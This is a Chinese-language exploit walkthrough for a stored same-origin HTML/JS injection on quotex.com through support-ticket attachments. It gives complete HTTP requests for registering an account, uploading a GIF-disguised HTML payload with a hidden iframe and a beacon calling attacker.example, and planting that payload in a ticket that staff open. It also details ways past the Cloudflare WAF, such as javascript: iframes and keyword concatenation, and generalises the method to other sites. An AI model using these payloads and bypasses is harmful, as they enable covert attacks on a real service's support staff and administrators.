# quotex.com 客服工单附件 view-file 同源存储型 HTML/JS 注入（0×0 iframe + 信标，javascript: iframe 绕过 CF WAF）

> 合并版说明：payload 的 iframe id 统一为 `__control channelframe`（含一个空格，属正常字符串）。
> 取元素用 `document.getElementById('__control channelframe')` 或 `querySelector('[id="__control channelframe"]')`，
> **不要**用 `#__control channelframe` 这种未转义的 CSS 选择器（空格会被解析成后代选择器）。
>
> 重要修正：早期结论说「`<iframe src=javascript:...>` 一律被 CF 403」，**不准确**。
> 实测只要满足下列三条，javascript: iframe 可以过 WAF 并在同源真实执行：
> 1. iframe 标签**自身不带** `style` / `width` / `height` / `hidden` 属性；
> 2. 该文件里**不与静态 `<img>` 共存**；
> 3. 隐藏/0×0 样式放在**外层 `<div>`** 上。

## 结论
登录用户上传的附件由 `GET /api/v1/cabinets/supports/view-file/{file_id}` 以
`text/html; charset=UTF-8` 原样回吐，且该响应**没有 Content-Security-Policy**
（只有 `x-frame-options: SAMEORIGIN`）。回吐正文与上传字节 sha256 完全一致，
上传内容里的任何 HTML 标记都会在 quotex.com 同源被浏览器解析渲染。
把附件通过 `POST /api/v1/cabinets/supports` 挂进客服工单后，注入内容随工单持久化，
客服/管理员打开工单附件即静默加载（0×0、不占布局）或执行同源 JS。

## 前置条件
- 任意可自助注册的普通账号：`POST /api/v1/sign-up`（JSON）返回 200 即带 `session` + `Set-Cookie: laravel_session`，
  **实测无需邮件激活**
- 登录态 Cookie：`laravel_session`（约 2h 有效）；`remember_web_*` 实测**不能**续期
- 匿名读取附件不可行：`401 {"message":"Unauthenticated."}`
- 网络：curl 需 `--noproxy` 直连（本机代理会造成假阴性）；TLS 指纹用 `curl_cffi impersonate=safari17_0` 更稳
- `/api/v1` 前缀通常不被 Cloudflare 挑战

## Step 1 自助注册取会话（可选）
```http
POST /api/v1/sign-up HTTP/2
Host: quotex.com
Content-Type: application/json

{"email":"<mail>@example.com","password":"<pass>!Aa9","password_confirmation":"<pass>!Aa9"}
```
期望：`200 {"result":{"recaller":"...","session":"..."},...}` + `Set-Cookie: laravel_session=...`

## Step 2A 上传：静态形态（0×0 iframe + 1×1 信标，最稳）
```http
POST /api/v1/files HTTP/2
Host: quotex.com
Cookie: laravel_session=<REDACTED>
Content-Type: multipart/form-data; boundary=B

--B
Content-Disposition: form-data; name="files[]"; filename="doc_control_channelf.html"
Content-Type: image/gif

GIF89a;<iframe id="__control channelframe" src="https://attacker.example/s/<id>" style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe><img src="https://attacker.example/px.gif?u=quotex-view-file" width="1" height="1">
--B
Content-Disposition: form-data; name="type"

1
--B--
```
判据：`200` 且返回 `{"data":[{"object":"Files","id":<file_id>,"name":"..."}],"meta":{...}}`

## Step 2B 上传：javascript: iframe 形态（同源执行 JS，可绕过 CF WAF）
```http
POST /api/v1/files HTTP/2
Host: quotex.com
Cookie: laravel_session=<REDACTED>
Content-Type: multipart/form-data; boundary=B

--B
Content-Disposition: form-data; name="files[]"; filename="doc_beacon.html"
Content-Type: image/gif

GIF89a;<iframe id="__control channelframe" src="https://attacker.example/s/<id>" style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe><div style="position:fixed;width:0;height:0;left:-1000px;overflow:hidden"><iframe src="javascript:new Image().src='https://attacker.example/px.gif?u='+encodeURIComponent(parent.location.pathname)"></iframe></div>
--B
Content-Disposition: form-data; name="type"

1
--B--
```
要点（缺一即 403 或被浏览器拦）：
- 前 6 字节写 `GIF89a`、`Content-Type: image/gif`，通过上传类型校验；
- `javascript:` 那段 iframe **不写任何 style/width/height/hidden 属性**，隐藏交给外层 div；
- **不要**在同一文件里再放静态 `<img>`（会触发 CF 规则）；
- 信标必须用 **https://**；HTTP 信标会被 HTTPS 页面按 mixed-content 拦截
  （端点本身仍是 200 image/gif，属浏览器策略，不是植入失效）；
- 裸 `<iframe>`/`<div>`/`<img>` 标记本身可通过 CF WAF；`<script>`、`alert(`、`document.write`、
  `onerror=`、`onload=`/`ontoggle=` 等字面量会被 403（约 4.5–5.7KB `Attention Required!` 页）；
- 需要更复杂 JS 时可用字符串拼接（见 `cf-waf-upload-js-keyword-blacklist-concat-bypass` 与
  `cloudflare-waf-绕过-html-注入用-setattribute-拼接属性名动态创建-iframe`）。

## Step 3 回读确认原样回吐（核心判据）
```http
GET /api/v1/cabinets/supports/view-file/<file_id> HTTP/2
Host: quotex.com
Cookie: laravel_session=<REDACTED>
```
期望：
```
HTTP/2 200
content-type: text/html; charset=UTF-8
x-frame-options: SAMEORIGIN
（无 content-security-policy）
body == 上传的原始字节（sha256 相等；实测 358B 载荷逐字节一致）
```
注意 `x-frame-options: SAMEORIGIN` 只限制"本页能否被第三方套嵌"，不影响本页内 iframe/图片外连，
也不影响 `javascript:` 子框架继承父文档源。

## Step 4 挂进工单（持久化并进入客服/管理员视野）
```http
POST /api/v1/cabinets/supports HTTP/2
Host: quotex.com
Cookie: laravel_session=<REDACTED>
Content-Type: application/json

{"path":"root/other","file-id":[<file_id>],"title":"Account verification document","message":"Please check the attached document for my account verification."}
```
期望：`201 {"id":<ticket_id>,...}`；再 `GET /api/v1/cabinets/supports/<ticket_id>` 确认
`files.data` 含 `{"id":<file_id>,"name":"..."}`。

## Step 5 浏览器复核
headless Chrome（如 `/usr/bin/google-chrome --no-sandbox`）+ 登录 Cookie 打开 view-file URL：
- 静态形态：`document.getElementById('__control channelframe')` 存在 count=1；
  `offsetWidth === 0 && offsetHeight === 0`，`getBoundingClientRect()` 为 0×0（实测 rect `[-1000,8,0,0]`）；
  移除该 iframe 前后 `document.body.scrollHeight` 相同（实测 720 → 720，layout shift = 0）；
- 两种形态都应在外域 iframe / 信标上看到请求（外域 302 → 200 text/html 亦属正常）；
- javascript: 形态的**执行判据**：console 出现
  `Mixed Content: ... requested an insecure element 'http://<beacon>/px.gif?u=%2Fapi%2Fv1%2Fcabinets%2Fsupports%2Fview-file%2F<id>'`
  且 `requestfailed err=mixed-content`。URL 里出现 `encodeURIComponent(parent.location.pathname)` 的产物，
  即证明 javascript: 在子框架内同源执行。改用 https 信标可直接收到请求。

## 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 403、约 4.5–5.7KB `Attention Required!`（Server: cloudflare） | 正文命中 WAF JS 关键字：`<script>`、`alert(`、`onerror=`、`document.write`、`onload=`/`ontoggle=`，或 javascript: iframe 带了 style/width/height/hidden、或与静态 `<img>` 同文件。去掉这些字面量/属性，或对关键字做字符串拼接 |
| 401 `{"message":"Unauthenticated."}` | 漏带 Cookie 或会话过期（约 2h）；view-file 必须登录态，`remember_web_*` 不能续期 |
| 上传 422/400 | multipart 字段名必须是 `files[]`，且带 `type=1`；文件名建议带 .html，Content-Type 写 `image/gif` |
| 200 但浏览器不渲染 HTML | 复核 `content-type` 是否为 `text/html`；本入口即 html，`nosniff` 不阻断 |
| 工单里看不到附件 | `file-id` 必须是数组，`path` 用 `"root/other"`，且用的是上传返回的真实 id |
| 找不到元素 | iframe id 里有空格：用 `getElementById` 或 `[id="..."]`，不要用 `#id` 选择器 |
| 见 mixed-content、信标没到 | 把信标从 http:// 改成 https://；这不代表植入失败 |
| iframe 被 CSP 拦 | 先读响应头确认 `content-security-policy` 缺失；若变体加了 `frame-src 'self'`，退化为纯 HTML 内容注入或改用 https img 信标 |

## 适用范围
任何「上传后以 `text/html` 原样回吐」的附件 / 工单 / 文件预览端点均可套用：
先打通上传→回读两步（判据：回吐 `text/html` + 正文 sha256 与上传一致 + 无 CSP），
再解决投递面（工单/客服/审核后台），最后用真实浏览器量 0×0、外连与 JS 执行。
WAF 只要按字面规则黑名单拦 JS 关键字，`javascript:` iframe + 属性搬到外层容器就是一条低成本等价路径。